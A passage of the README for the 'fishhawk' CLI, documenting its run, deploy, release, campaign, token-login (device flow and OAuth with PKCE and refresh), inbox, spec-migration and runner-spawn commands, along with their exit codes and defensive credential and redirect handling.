3. Hand `export.json` — which carries each run's public signing key and full chained audit trail — to the external party.
4. The external party runs `fishhawk-verify --export export.json`. It recomputes every entry hash and chain link with no backend trust required and exits `0` (every chain verified), `1` (one or more issues, e.g. `kind=hash_mismatch` for a tampered entry), or `2` (usage error: missing flag, unreadable file, malformed JSON).

A worked example of this flow, run against Fishhawk's own development audit log
and published with provenance + verification instructions, lives at
[`docs/compliance/`](../docs/compliance/) (E9.6 / #1609).

`run retry` takes the **stage** id from `fishhawk run status <run-id> --output json` (`.stages[].id`).
An operator can also reopen a succeeded acceptance stage if its verdict is
missing, a later verdict did not ship, or the audit history establishes a
different head to validate. The stage's own post-verdict scenario reports
alone leave the retry ineligible.

`run start --upstream-run-id UUID` names the upstream `feature_change` run whose `ci_green` / `review_merged` a standalone deploy-only `release` run's `required_upstream` pre-flight gate evaluates (E23.11 / #1417). Distinct from `parent_run_id` — a deploy-gate safety reference, not a lineage link. The value is validated locally as a well-formed UUID before the round-trip; a malformed value exits with usage error without calling the backend.

`run start --applies-to-override --applies-to-override-reason "<why>"` forces the run past the workflow's `applies_to` routing declaration when the change does not satisfy it (E53.3 / #2226). The reason is **required**: the CLI refuses an empty or whitespace-only reason with a usage error before any backend round-trip, mirroring the API's own `400 validation_failed`, so the bypass is never unexplained. Passing a reason *without* `--applies-to-override` is also a local usage error — the API ignores a lone reason, so the run would be refused by `applies_to` while the operator believed the override was set. An accepted override records a `run_admitted_applies_to_override` audit entry — that entry, not the request, is the override's source of truth, and the plan gate reads it to suppress its own deferred rejection. The reason travels as typed and is recorded with surrounding whitespace trimmed. Prefer amending the workflow's `applies_to` declaration, or starting under a workflow that accepts the change: an amended declaration is a reviewable change, an override is an audited bypass.

`deploy` drives a run's deploy stage from the terminal. `deploy status` shows the deploy stage state plus the persisted `deployment` artifact (environment, ref, external run URL, outcome, and a rollback handle when one exists), or `deployment: (not yet recorded)` when no deployment has been attached yet. `deploy approve` / `deploy reject` decide the deploy stage's pre-execution gate through the same approvals endpoint as `plan`; `deploy approve` additionally requires the `write:deploy` scope, enforced server-side (ADR-038 / #1390) — a token without it surfaces a `403 insufficient_scope` (`required_scope: write:deploy`) verbatim. `deploy approve` requires `--environment=<allowed_env>` (one of the deploy stage's `allowed_environments`); the CLI composes it into the approval comment as `--environment=<env>`, which the backend deploy pre-flight parses (an absent or disallowed value is rejected `422 deploy_environment_not_allowed`). Pass `--override-freeze` to permit a deploy during a declared `change_freeze` (it appends a standalone `--override-freeze` token to the comment; only meaningful when the deploy stage declares `change_freeze`). `--reason` stays free-text and is appended after the flags — but it is rejected if it carries a standalone `--override-freeze` token unless `--override-freeze` is also set, and `--environment` must be a single whitespace-free token, so neither can smuggle a flag past the pre-flight. This composition is byte-for-byte identical to the MCP `fishhawk_approve_deploy` tool. `deploy reject` needs no environment and routes through the standard advance path. `deploy rollback` re-dispatches the same delegating pipeline down its rollback path (Fishhawk holds no prod credentials, so a rollback is just another delegating trigger); it only applies to a settled deploy (`409 deploy_not_settled` otherwise) and a run whose cached spec carries a delegating deploy stage (`422 rollback_unconfigured` otherwise).

`approve-review-gate <run-id> --attest "..."` approves a **human-executor review gate** — the `confirm` stage of `backlog_grooming`, which records that a human checked the FORGE rather than the run summary (E54.55 / #3051). It replaces the raw curl `docs/GROOMING_RUNBOOK.md` §5 documented, and the ergonomic win is stage resolution: it takes the RUN id and finds the run's `type: review` stage parked at `awaiting_approval` itself, rather than making you fetch the stage id first. An empty or whitespace-only `--attest` is refused LOCALLY with a usage error before any HTTP hop — the attestation IS what the gate records, so a typo never reaches the wire. Three named backend refusals each get a distinct operator-readable explanation printed AFTER the verbatim envelope, never instead of it: `400 attestation_required` (the approve carried an empty comment), `403 self_decision` (a run-bound agent token), and `403 operator_agent_forbidden` (a delegated operator-agent token). **The two agent-identity refusals are the gate working as declared, not a misconfiguration** — the gate declares `executor: human` with `not: [agent]`, so it needs a HUMAN-held operator credential. That is also why **no MCP verb exists for this gate and none will**: an MCP tool runs under exactly the delegated operator-agent identity the second refusal names. A `409 review_stage_managed_by_github` renders the `details.admission_reason` ladder: `pull_request_managed` means you are looking at a PR-merge-managed review stage (approve it by merging the pull request), and every other reason names a fail-closed resolution failure against the run's CACHED workflow spec; a 409 carrying no `admission_reason` prints the verbatim envelope and invents nothing. Re-running the verb after a successful approval is a **labeled no-op**: the approval advanced the stage out of `awaiting_approval`, so the verb reports the prior approval and submits nothing (the approvals endpoint is not dialed). The backend's own same-stage-same-subject `duplicate_submission` labeling (#986) is still rendered for the narrower window a concurrent approval can produce.

`release` drives the operator release loop from the terminal (E33.5 / #1590, ADR-051). `release preview --repo R --from REF --to REF` renders the release notes for the ref range **without persisting** — the backend returns `text/markdown`, so `--output text` writes the markdown verbatim and `--output json` wraps it as `{"markdown": "..."}`. The rendered notes carry an advisory `suggested bump:` semver hint. `release prepare` persists those same rendered notes as a `release_notes` artifact keyed to `--stage-id` (a required, locally-validated UUID — artifacts are stage-scoped), echoing the artifact id + content hash + markdown; the artifact id feeds `cut` and `publish`. `release cut --repo R --run-id UUID --artifact-id UUID --version V` records the operator's ratified version decision as a `release_cut` audit entry on the run's chain (`--bump-level` is an optional advisory level recorded verbatim; `--stage-id` optionally keys the entry). **`cut` records the decision only — Fishhawk pushes no git tag.** Tagging the release stays a human `git tag` / `git push` action per the delegating posture (Fishhawk holds no push credentials for your release tags), and the text output prints a `note:` reminding you to push the tag yourself. `release publish --repo R --tag T --run-id UUID --artifact-id UUID` writes the persisted notes markdown to the existing GitHub Release body and, on a mutable Release, the fixed-name `release-notes.md` asset, then records a `release_published` audit entry; it is idempotent on content hash server-side, and the `published` / `idempotent` flags in the output distinguish a real publish from a no-op re-invoke. An immutable Release has locked assets, so it gets the body only: the output shows `asset: false` and `asset_skipped: release_immutable`. All four verbs are authenticated; `prepare`, `cut`, and `publish` are writes requiring the `write:runs` scope (a token without it surfaces `403 insufficient_scope` verbatim). Run-id, artifact-id, and stage-id values are validated locally as well-formed UUIDs before the round-trip; a malformed value exits with a usage error without calling the backend.

`campaign` drives a campaign — the parent record of an epic-driven multi-issue run (ADR-047 / #1437) — from the terminal. `campaign start --repo R --epic E` mints a campaign from an epic ref (`issue:N`, `#N`, `N`, or a `.../issues/N` URL; normalized to the canonical `issue:N` the API expects) by decomposing the epic's child issues into a wave-ordered DAG; `--pause-policy pause_campaign|pause_item` (validated locally before the round-trip) sets what the auto-driver pauses on a gate hand-off, omitted to take the backend default. `--operator-agent <json|@file>` sets an optional campaign-level `operator_agent` delegation override (literal JSON, or `@path` to read it from a file; validated as JSON locally) that wholesale-replaces — never merges with — every issue-run's per-workflow `operator_agent` contract for the whole campaign; an explicit `{}` is a valid override that delegates no knobs (page on every action), and omitting the flag leaves each issue-run on its workflow default. `campaign status <campaign-id>` renders the campaign block, the distilled `next_action` (action + issue ref + detail), and a per-issue run grid (one line per item: issue ref, state, and its run id or `-` when unlinked). `campaign list` pages campaigns (`created_at` descending) with optional `--repo` / `--state` filters. `campaign resume <campaign-id>` hands a paused campaign back to the auto-driver after a human owned a run gate; a campaign with nothing to resume surfaces `409 campaign_not_paused`, and a token missing `write:campaigns` (required by `start` and `resume`) surfaces `403 insufficient_scope` verbatim.

**Device login.** `fishhawk token login` uses GitHub by default. Select GitLab with `--provider gitlab`. Unless overridden, the CLI discovers the device client at `GET /v0/tokens/login`, prints a user code and verification URL, and polls while you authorize in the browser. It sends the forge access token to `POST /v0/tokens/login`. The backend verifies the token, checks operator repository permission, and requires every workspace entry the person has to be an active admin entry (`insufficient_role`, see [who can create credentials](../docs/deploy/self-hosted.md#who-can-create-credentials)). By default the CLI omits `scopes`, saves the ordinary credential and prints the subject, scopes and expiry. `fishhawk token list` shows ordinary local credentials by backend without contacting the server or printing bearer secrets.

**Dedicated ADR credential (#6355).** `--adr-ratify` is client configuration under ADR-161 D1. It selects a credential for this login only. Use one of the following commands.

```sh
fishhawk token login --provider github --adr-ratify
fishhawk token login --provider gitlab --adr-ratify
```

Only the Fishhawk mint requests `["adr:ratify"]`. The forge grants remain `read:user` for GitHub and `read_api` for GitLab. The backend binds an accountless token to the verified forge host and immutable user ID. The CLI requires HTTP 201 and `auth_method=oauth`, then saves the credential separately by provider and backend. Keep the printed token ID and file path for revocation. Ordinary CLI commands, refresh, doctor, MCP and `fishhawk token list` ignore these files.

Use a fresh opt-in login to rotate or replace an unbound credential. Changing scopes cannot establish identity. Re-login replaces the local entry without revoking the previous token. As the owner, revoke the old ID with `DELETE /v0/tokens/{token_id}` and follow the [credential cleanup instructions](../credstore/README.md#revoke-and-remove-a-dedicated-credential). This login adds no ratification route and leaves manual ratification and human approval unchanged.

For both device login modes, a failed mint stops without an ordinary retry. HTTP errors show the status, recognized error code and validated `error.details.reason` when available, with local guidance. For example, `rate_limited` and `forge_refused_401` distinguish throttling from an authentication refusal. The CLI discards mint error messages, upstream bodies and raw transport errors. A refused cross-origin redirect names only the two origins.

**Redirect policy on the device-flow and mint calls (E66.47 / #2864).** The HTTP client `token login` drives the device flow and the mint with (`tokenHTTPClient`) follows only **same-origin** redirects, bounded by an explicit cap of **10** — setting a `CheckRedirect` policy displaces the stdlib's default policy, which is what supplies that cap, so it is restated deliberately. A **cross-origin** hop, or an `https`→`http` scheme downgrade (a different origin by this definition), is **refused before any bytes reach the redirect target**, with an error naming both origins as `scheme://host` and nothing else — the redirect target's path and query are attacker-chosen, so they are unwrapped out of net/http's `*url.Error` rather than surfaced. This matters because Go replays the request **body** on a `307`/`308`: a redirect on the GitLab or GitHub poll would forward the `device_code`, and one on `POST /v0/tokens/login` would forward the forge access token. Same-origin hops are still followed — a forge or backend behind a path-normalizing proxy legitimately redirects within its own origin, and the credential never leaves the origin it was addressed to; that is the same shape as the server-side `backend/internal/identity/gitlab.go` policy, and deliberately weaker than `credstore.RefuseRedirect` above, which follows nothing at all. **This is defense in depth, not a guarantee about an untrusted backend**: discovery's `base_url` is still operator-trusted input, so an operator who points the CLI at a hostile backend is already compromised — the policy hardens a misconfigured or partially-compromised path. The residual is a deployment that RELIES on a cross-origin redirect for these endpoints (an `http` backend URL fronted by an `https` redirect, a vanity forge host redirecting to its canonical one): that configuration worked before and now fails with an explicit error; point `--backend-url` / `FISHHAWKD_GITLAB_BASE_URL` at the post-redirect canonical origin the error names.

**`--oauth`: the OAuth 2.1 public-client login (E66.5 / #2393, ADR-076 slice 4).** `token login --oauth` does not talk to a forge at all; it logs in against the backend's **own** authorization server (`fishhawkd --oauth-issuer`) and stores a **short-lived, refreshable** credential instead of a non-expiring `fhk_` token. The flow, in order (`cli/cmd/fishhawk/oauthlogin.go`): (a) RFC 8414 discovery — `GET {backend}/.well-known/oauth-authorization-server` for the `authorization_endpoint` + `token_endpoint` (a backend with no AS answers `503 oauth_as_unconfigured`, surfaced verbatim plus the `--oauth-issuer` hint; a document not advertising PKCE `S256` is refused before any secret is generated) and `GET {backend}/.well-known/oauth-protected-resource` for the RFC 8707 `resource` identifier the authorize request must carry; (b) a 32-byte `crypto/rand` PKCE `code_verifier` with its `S256` challenge, and a 32-byte `state`; (c) an RFC 8252 §7.3 ephemeral loopback listener bound to `127.0.0.1:0` **explicitly** (never a wildcard, never `localhost`), whose port forms the `redirect_uri` `http://127.0.0.1:<port>/callback`; (d) the browser is launched at the authorize URL and the URL is **always printed** to stderr as well, so a headless terminal copies it; (e) **exactly one** callback is accepted — a `state` that does not match (constant-time compare) is refused **before any token exchange**, an `error=` parameter is surfaced with the server's `error` / `error_description`, an RFC 9207 `iss` naming a different issuer is refused, an absent `code` is refused, and a second request answers `409` without consuming anything (a browser's favicon probe is a `404` that consumes nothing either); (f) the code is exchanged at the token endpoint as a **public** client — `code` + `redirect_uri` + `client_id` + `code_verifier` + `resource`, **no** `client_secret` and **no** `Authorization` header (the endpoint refuses both) — with a non-2xx decoded as the RFC 6749 §5.2 envelope and its `error` code named, and the exchange client following **no redirects at all** (`credstore.RefuseRedirect` — the same policy the refresh path installs: a `307`/`308` would replay the code and PKCE verifier at another origin, and a `301`/`302`/`303` or an `https`→`http` hop is refused for the same reason); and (g) the access token, the **rotating** refresh token, the `client_id`, the `token_endpoint`, `issued_at` and `expires_at` are stored via `credstore.Store`, which is everything the automatic refresh below needs. No `scope` is requested: the server defaults an absent scope to the client's registered scope (or its whole vocabulary), so the operator's registration decides the authority. `--oauth` cannot be combined with the device-flow flags `--provider`, `--client-id` or `--adr-ratify` (even `--adr-ratify=false`), and `--oauth-client-id` cannot appear without `--oauth`: each combination is a usage error naming the flag, refused before any dial, rather than one flag being silently ignored. Ordinary device login remains the default.

**One-time operator setup for `--oauth`.** The CLI presents a plain public `client_id` (default `fishhawk-cli`, override with `--oauth-client-id`) that hosts no CIMD document, so the operator registers it **once** per backend, with the **portless** loopback redirect (RFC 8252 §7.3 lets the server ignore the CLI's ephemeral port at match time and deliver the code to it):

```sh
fishhawkd oauth client register --client-id fishhawk-cli --redirect-uri http://127.0.0.1/callback --token-endpoint-auth-method none --grant-type authorization_code --grant-type refresh_token
```

That exact URI shape is pinned by the shared fixture `testdata/wire/oauth_cli_redirect_uri.json`: the CLI test proves the generator emits it (and that this README carries the command above), and the backend test `TestMatchRedirectURI_CLIGeneratedLoopbackMatchesRegistered` drives it through the server's own matcher, since this module cannot import backend internals.

**Automatic refresh of a stored `--oauth` credential (E66.5 / #2393, shared `credstore` refresh).** Access tokens from the authorization server are short-lived (the backend default is 15 minutes, `--oauth-access-token-ttl`), so every subcommand's credential ladder (`newClient` in `run.go`, and `fishhawk doctor`'s `resolveDoctorCredential`) refreshes the stored credential **before** using it once it is inside its proactive-refresh margin — `credstore.RefreshSkew`, derived from the credential's own lifetime (2 minutes at the 15-minute default, floored at 30s, capped at half the lifetime). The refresh is `credstore.RefreshStored`: an RFC 6749 §6 `grant_type=refresh_token` POST as a public client (no `client_secret`, no `Authorization` header) whose load → refresh → store sequence runs under an **exclusive file lock** on a sibling of the credentials file, with the credential **re-read under the lock**, so two consumers sharing one store (this CLI and `fishhawk-mcp`, or two CLI invocations) never both present the same refresh token — the loser of the race uses its sibling's freshly stored credential instead of tripping the server's reuse detection, which would revoke the whole lineage. `credstore.Store` takes the SAME lock, so a `token login` write racing a rotation cannot rename its stale merge over it (the store is one shared JSON file, so that race is cross-backend too), and the lock wait is **bounded and cancellable** — 10s, honouring the caller's context — so a suspended peer holding the lock fails loud instead of wedging the verb past its deadline. The rotated refresh token is persisted before it is used; a rotation that is not on disk is burned. **A refresh that fails is fatal for the verb, not silent:** the CLI stops with `the stored Fishhawk credential for <url> could not be refreshed (...): re-run `fishhawk token login --backend-url <url>`` before any request is sent (the client's transport refuses every request with that error), and an expired credential that carries nothing to refresh with fails the same way naming the expiry. A device-flow `fhk_` credential has no refresh token and is never refreshed; a nil `expires_at` still means non-expiring. `fishhawk doctor` reports the outcome on its token rung (`stored credential (refreshed at <token endpoint>)` versus `stored credential (fishhawk token login)`), so a failed refresh is visible there rather than degrading to "no credential".

**`--provider gitlab` (E66.4 / #2392).** The discovery response carries a `providers` array — one entry per federated provider the backend has configured, each with that provider's **device** `client_id` (the NON-Confidential application's id, not the confidential browser-sign-in one) and, for gitlab, the instance `base_url`. `token login` selects the entry matching `--provider` and drives the matching endpoints: GitHub's `{oauth}/login/device/code` + `/login/oauth/access_token`, or GitLab's `{base}/oauth/authorize_device` + `{base}/oauth/token` with the RFC 8628 `urn:ietf:params:oauth:grant-type:device_code` grant, `scope=read_api`, and no `client_secret`. Two GitLab-specific wire differences the CLI absorbs: the bodies are `application/x-www-form-urlencoded` (not JSON), and GitLab (Doorkeeper) serves the RFC 8628 §3.5 poll states as OAuth errors on **HTTP 400**, so a decodable 400 is treated as a poll state rather than a transport failure. The selected provider rides on the mint POST, so the minted token is stamped with the forge that actually verified you.

Four refusals, each deliberate rather than a silent fallback: a `--provider` outside `github|gitlab` exits usage before any network call; a provider the backend does **not** advertise is refused naming the configured set (never satisfied from another forge's entry, which would drive the wrong instance and mint under an identity you did not ask for); a `gitlab` entry advertised without a `base_url` is refused naming `FISHHAWKD_GITLAB_BASE_URL` rather than issuing requests against a bare `/oauth/...` path; and an advertised entry with an empty `client_id` is refused as before. Against a backend **predating** the array, the legacy top-level `provider`/`client_id` are used — but only for the provider they actually name, so an old GitHub-only backend refuses `--provider gitlab` instead of driving it with a GitHub client_id. `--client-id` / `FISHHAWK_OAUTH_CLIENT_ID` still overrides the advertised id (but only the deployment's own device client can mint, #4627); for `gitlab` discovery is still consulted, because a flag cannot supply the instance `base_url`.

The credential store now ships as the shared top-level [`credstore/`](../credstore/README.md) Go module (#2389 / ADR-076), consumed by both this CLI and the `fishhawk-mcp` server — promoted out of `cli/internal/credstore` so the backend-module MCP binary can import it without inverting the module hierarchy. Ordinary credentials share one JSON file at `$XDG_CONFIG_HOME/fishhawk/credentials` (falling back to `~/.config/fishhawk/credentials`), written mode `0600` (the directory `0700`) because it holds live bearer secrets. It maps a backend URL to the credential minted for it, so one store can hold tokens for several backends. **Token precedence:** every subcommand resolves its bearer token as `--token` / `FISHHAWK_TOKEN` first — an explicit flag/env value **always wins** — and only falls back to the stored credential (keyed by `--backend-url`) when that is empty. A **missing or unreadable** store degrades silently to no token, so dev backends with stubbed auth keep working; a **present** credential that needs a refresh and cannot get one, or that is expired with nothing to refresh with, does NOT degrade — it fails the verb with the `fishhawk token login` error (see the automatic-refresh paragraph above). (`fishhawk-mcp` reads the same store but, unlike the CLI, fails closed at startup when no usable token is found — see its [README](../backend/cmd/fishhawk-mcp/README.md#token-resolution-ladder-2389--adr-076).)

`run watch` is the operator's **blocking wait-for-a-stage-to-settle** verb (E32.3 / #1550). Launch it (typically detached) alongside a `fishhawk_dispatch_stage` to block until a stage settles instead of grepping the per-run runner log for a guessed event name — the fragile contract that silently stalled runs when the guessed name never appeared. It resolves the stage id from `--stage <type>` (default `implement`; the operator passes a stage TYPE, not a raw id), then polls two already-existing long-poll endpoints: the durable `(run_id, stage_id)` stage-wait (`GET /v0/runs/{run_id}/stages/{stage_id}?wait`, #1252) and, when `--until` is `amendment` or `any`, the run's pending scope amendments (`GET /v0/runs/{run_id}/scope-amendments?wait`, #1035). `--until terminal|amendment|any` (default `any`) selects the settle condition. It exits with a distinct code per outcome class — `0` terminal-ok (the stage settled succeeded or a parked `awaiting_*` state), `1` failed (state `failed` or a non-nil `failure_category`) OR a transport/lookup error, `3` amendment-pending, `4` timeout (`--max-duration` elapsed, default 50m) — and writes **exactly one** JSON summary line to stdout (`{run_id, stage_id, stage_type, until, outcome, state, exit_code}`, `outcome` one of `terminal_ok|failed|amendment_pending|timeout|error`) so a caller can `jq` the last stdout line regardless of exit class. A settled stage ends the wait for **every** `--until` mode, including `amendment` — once the stage is terminal no amendment can arrive, so `--until amendment` returns the terminal outcome rather than hanging. `--poll` is the per-iteration stage-wait long-poll seconds (default 15, clamped to the backend's 30s cap). It changes no backend or runner code; it reuses endpoints that already exist.

`audit list` outputs NDJSON (one entry per line) when `--output json` is set so a long page can be piped through `head`/`tail` without breaking the parser.

`audit tail` polls the audit endpoint on a configurable interval (default 2s, minimum 500ms) and prints new entries as they land. It exits cleanly on Ctrl-C. There's no server-side SSE today — if streaming demand grows we'd add one and migrate the client.

## Captain request inbox (ADR-159 D3–D6, #5939)

`fishhawk inbox` lists open requests and display-only escalation references
across all visible repositories. Use `--repo acme/app` to narrow the list and
`--state` to select `open`, `closed`, `all`, `answered`, `done`, `declined`,
`withdrawn`, `dismissed` or `retired`. Individual request states exclude
escalations. Reads and terminal previews need `read:audit`.

The CLI follows the server's cursors in order. Entries can change between
pages. Repeat entries are shown once, at their first valid occurrence.
Concurrent changes can also make an entry disappear from this listing.
Run the list again for a fresh view. Each escalation occupies one line with
its sequence, sender role, anchor and age in seconds. Stderr carries the
completeness notice, first page's closed escalation count and any truncation,
skipped row or damaged request totals.

Use a human credential with `write:approvals` to reply. Each reply needs a
repository. An explicit `--repo` wins over the checkout's Git origin, including
for nested namespaces. Match the spelling and case exactly. IDs start with
`D` (decision) or `A` (action) followed by 1–18 digits without a leading zero.
The prefix and answer choice are case-insensitive.

| Reply | Example |
|---|---|
| Select one letter | `fishhawk inbox answer D7 A --repo acme/app` |
| Supply another answer | `fishhawk inbox answer D7 other --text "Stage first" --repo acme/app` |
| Report completion | `fishhawk inbox answer A3 done --repo acme/app` |
| Decline with a reason | `fishhawk inbox answer A3 declined --reason "Missing access" --repo acme/app` |
| Dismiss with the default note | `fishhawk inbox dismiss A3 --reason moot --repo acme/app` |
| Override the note | `fishhawk inbox dismiss A3 --reason duplicate --note "Already tracked" --repo acme/app` |

Only `other` accepts `--text` and requires nonblank text. A letter, `other`
and `done` accept an optional `--reason`. A dismissal requires `moot`,
`duplicate`, `answered_elsewhere` or `misaddressed`. The reason code is the
default note. A nonblank `--note` overrides it.

Interactive replies require Linux or macOS. With stdin and stdout on
terminals, even `--yes` leaves the preview and prompt in place. Inspect the
server's block and the proposed reply. The CLI never runs a displayed command.
It discards pending input just before asking `Send reply?`. Wait for the
question, then enter `y` or `yes` and press Return to send one confirmed
reply. The preview takes no lock. Confirmation grants no authority and
satisfies no gate.

If either stream is redirected, replies require `--yes` and send a single
unconfirmed POST without a preview or prompt. Redirected stdout preserves
each complete server text envelope byte for byte. Reply metadata, including
the recorded state, credential kind, confirmation and flags, goes to stderr
when stdout is redirected. An unknown flag or confirmation differs from
`false`. Relay the whole envelope or its qualified reference.

A host's shell escape, such as `!fishhawk inbox`, may provide no terminal.
In that case the CLI asks for `--yes` to reply, as in
`!fishhawk inbox answer D7 A --repo acme/app --yes > receipt.txt`.
Only piped or redirected stdout carries the complete envelope. On a
pseudo-terminal the CLI prints the inner text without the envelope.
Hosts that pass output to an agent must use a pipe.

Exit 0 means success, 2 means incorrect usage and 1 covers cancellation,
service failures and damaged or unwritable output. Unsupported list rows
are skipped. Damaged requests cause exit 1 after the remaining pages.
For `captain_request_not_found`, check the reported repository and pass
`--repo` explicitly. An agent can receive `captain_request_requires_human`
and a concurrent close can return `captain_request_closed`. If a reply may
have been recorded, inspect `fishhawk inbox --repo acme/app --state all`
for that qualified ID before doing anything else. The CLI never resends it.

Inbox flags are client configuration outside the environment-name counts.
The common `--backend-url`, `--token` and per-request `--timeout` flags apply
to all three commands.

## Spec migration internals (`fishhawk migrate-spec`, E52.8 / #2220)

`migrate-spec` translates a workflow-v1 `.fishhawk/workflows.yaml` into workflow-v2 and prints an
**approval-eligibility report** — a per-gate before/after of who can approve what. The report, not
the migrated bytes, is the product: a spec migration is an authorization change, so the operator
reads the diff first and opts into the write second.

The translation edits **yaml.v3 nodes** (`cli/internal/spec/migrate.go`), never round-tripping
through a typed struct, so comments and key ordering survive. It **refuses rather than guessing**
across ten named branches — an `all_of` over a multi-member role, a team-valued role, a bare
`reviewers.agent` count, a duplicated constraint kind, a version-major-0 source, and five more —
and every refusal aborts the whole migration, writing nothing under any flag. `limit_usd`,
`min_permission`, `member_of` and `not:` are never fabricated; where dropping `not:` widens a
gate's eligible set, the report says so per gate.

Output matrix — stdout carries the report in every cell, never the migrated YAML:

| Invocation | Effect |
|---|---|
| (no output flag) / `--report-only` | report only; writes nothing |
| `--out PATH` | write there; refuses to clobber an existing PATH (exit 1) |
| `--in-place` | rewrite the source file |
| `--out` with `--in-place`, or `--report-only` with either | usage error (exit 2) |

A delegation block that would otherwise collapse to `autonomy: <tier>` is deliberately kept in
explicit `actions` matrix form when it carries a rationale comment on a `may_*` knob key or on
`must_page_human` — only the matrix has a key to carry that comment onto, and both forms expand to
the same delegation, so nothing widens or narrows. A comment on the `operator_agent:` key itself
does not block; it rides onto the emitted `autonomy` key.

**`tierExpansion` is a structural twin of `backend/internal/spec`'s `expandTier` (E52.18 / #2341).** Both encode the same three tiers, class entries and page list, but they cannot share a Go implementation across the module wall. The shared proof surface is `docs/spec/tier-expansion-fixtures.json`, mirrored into `cli/internal/spec/testdata/` by `scripts/sync-schemas`. `TestTierExpansionCorpus_CLIMatches` asserts `tierExpansion` against every corpus row AND synthesizes a v1 operator_agent block from each row and runs it through `MigrateBytes`, confirming the codemod collapses it to `autonomy: <tier>`.

Exit codes: `0` migrated or already-v2 no-op, `1` refusal / output-validation failure / refused
overwrite, `2` usage or I/O. Full contract, translation table and refusal taxonomy:
`docs/spec/workflow-migration.md`.

## Local-runner spawn (`fishhawk runner start`, E22.9 / #407)

`fishhawk runner start --run-id … --stage-id … --workflow … --stage …` (`cmd/fishhawk/runner.go`) is a thin wrapper
around the `fishhawk-runner` binary. It composes the runner's argv from the operator's config — backend URL via
`--backend-url`, token via the `FISHHAWK_API_TOKEN` env — auto-detects `--github-repo` from
`git remote get-url origin` when not set on a github run, passes `--no-pr` through only when given (default off:
the implement stage pushes and opens the change request), and derives `--agent` from the stage row (below).

- **Test seams:** four seams (`runnerStartCommand`, `runnerBinaryLookPath`, `gitRemoteOriginURL`, `runnerNewClient`)
  let unit tests assert on the constructed argv without actually spawning the binary or reaching a backend.
- **Binary resolution order:** `--runner-binary` flag > `FISHHAWK_RUNNER_BIN` env > `exec.LookPath("fishhawk-runner")`.

It closes the Phase C dev loop with #406's runner flags as the substrate.

### Forge target: `--forge` / `--gitlab-base-url` and the pre-spawn run read (E45.46 / #3463)

A run row carries its forge, and a gitlab run must be spawned with `--forge gitlab --gitlab-base-url <url>` or the
runner targets api.github.com for the implement-stage push + MR open. `runner start` therefore takes two new flags —
`--forge` (`github | gitlab`; omitted derives from the run row) and `--gitlab-base-url` (the GitLab instance root;
omitted derives from the run row's `forge_base_url`) — and, symmetric with the MCP spawn producers
(`fishhawk_run_stage` and its siblings), resolves them **fail-closed** from the run row.

**When the row is read.** Whenever ANY of `--forge`, `--github-repo`, or (for a gitlab target) `--gitlab-base-url` is
omitted, the verb performs ONE single-run `GET /v0/runs/{id}` via `runnerNewClient` BEFORE the origin auto-detect and
BEFORE the argv build — the single-run route is the only one the backend serves `forge_base_url` on (the list route
deliberately omits it). With `--forge github --github-repo <slug>` both explicit, the verb skips this run read, as
before; it still makes the stage read described under "Stage provider". Explicit flags always win over the row.

**Fail-closed rules on an unreadable row** (backend unreachable, non-2xx, or a non-UUID `--run-id`):

| Flags given | Outcome |
|---|---|
| `--forge` omitted | **REFUSES to spawn** (`exitFailure`), naming the run id, the read error, `--forge` and backend reachability (`--backend-url` / `FISHHAWK_BACKEND_URL`). Never a github default with a warning — a gitlab run spawned as github is the silent wrong-forge class this closes. |
| `--forge gitlab` explicit, `--gitlab-base-url` and/or `--github-repo` omitted | REFUSES, naming each missing flag: the forge is known but the spawn still needs what the row would have supplied. |
| `--forge github` explicit, only `--github-repo` omitted | Falls through to today's origin auto-detect: the forge is known, and the run-row repo default is a convenience the github path never had. |

**Resolution on a readable row.** forge = flag, else `row.forge`, three-way: empty (a backend predating the field) or
`"github"` → github; `"gitlab"` → gitlab; any other value → **REFUSES to spawn** (`exitFailure`) naming the run id and
the unknown value, before any spawn — the CLI knows only github and gitlab, so pass `--forge` explicitly or rebuild the
CLI against the backend that minted the run. This mirrors the MCP spawn producers' `resolveRunForgeTarget` unknown-forge
arm (`backend/internal/mcpserver/run_stage.go`, E45.59 / #3505). For gitlab: base URL = flag, else `row.forge_base_url`; still empty → REFUSES before any spawn naming
`--gitlab-base-url` and the two server-side remedies (`FISHHAWKD_GITLAB_BASE_URL` on fishhawkd, or re-registering the
installation with `--forge-base-url`). repo = flag, else `row.repo` (the project's `path_with_namespace`, nested groups
intact) — the github.com-only `detectGitHubRepo` is skipped on gitlab. The argv then appends
`--forge gitlab --gitlab-base-url <url>` right after `--github-repo` (the runner keeps `--github-repo` as the project
slug on both forges); a github run emits nothing new, so its argv is byte-identical to before. After the runner exits,
the GitHub sticky status comment (`postOrEditStatusComment`, posted via `gh`) is skipped for a gitlab run.

### Stage provider: `--agent` from the stage row ([#5095](https://github.com/kuhlman-labs/fishhawk/issues/5095))

`runner start` runs a stage under the provider its cached workflow declares, the same way the local MCP spawn verbs do.
After forge and repo resolution and before the argv build, it makes ONE `GET /v0/runs/{id}/stages` via
`runnerNewClient`, finds `--stage-id`, and maps that row's `executor`. It always makes this read, so the verb now needs
a reachable backend before the spawn. The runner it spawns already needs the same backend for `--fetch-prompt` and
`--upload-trace`.

| Stage row `executor` | Runner argv |
|---|---|
| `kind` other than `agent` | no `--agent` (runner default) |
| empty `ref` | no `--agent` (runner default) |
| `claude-code`, `codex`, `antigravity` | `--agent <ref>` |
| `claudecode` | `--agent claude-code` |
| anything else | **REFUSES** with `unsupported_executor_agent` |

Values are trimmed first. **Residual:** an agent stage with an empty `ref` (a legacy row) cannot be told apart from one
that wants the default, so it keeps the runner default rather than refusing.

**Every failure refuses to spawn** (`exitFailure`), naming the run, the stage and a remedy. A stage whose provider cannot
be established must not silently run under the default:

| Failure | Remedy named |
|---|---|
| non-UUID `--run-id` (refused before the read) | pass the run's UUID |
| stage read fails (backend unreachable or non-2xx) | fix backend reachability (`--backend-url` / `FISHHAWK_BACKEND_URL`) |
| `--stage-id` is not in the run's stage list | pass the `--stage-id` of a stage in this run |
| unsupported provider | correct `executor.agent` in the workflow source and start a new run; a run keeps the workflow it was admitted with |

Each also names the override: this verb adds no `--agent` flag, so to run a stage under a chosen provider, or when the
backend read is the problem, invoke `fishhawk-runner --agent <provider>` directly. Set
`FISHHAWK_STAGE_EXECUTION=manual` for it, as this verb does: it says that a person started the runner for whatever
attempt of the stage is current. Without it the backend refuses the prompt of a plan stage that was attempted before.

The mapping is a hand mirror of `stageRunnerAgent` in `backend/internal/mcpserver/run_stage.go` and the runner's
`selectInvoker`, because the modules share no code. A provider missed here refuses loudly rather than choosing the wrong
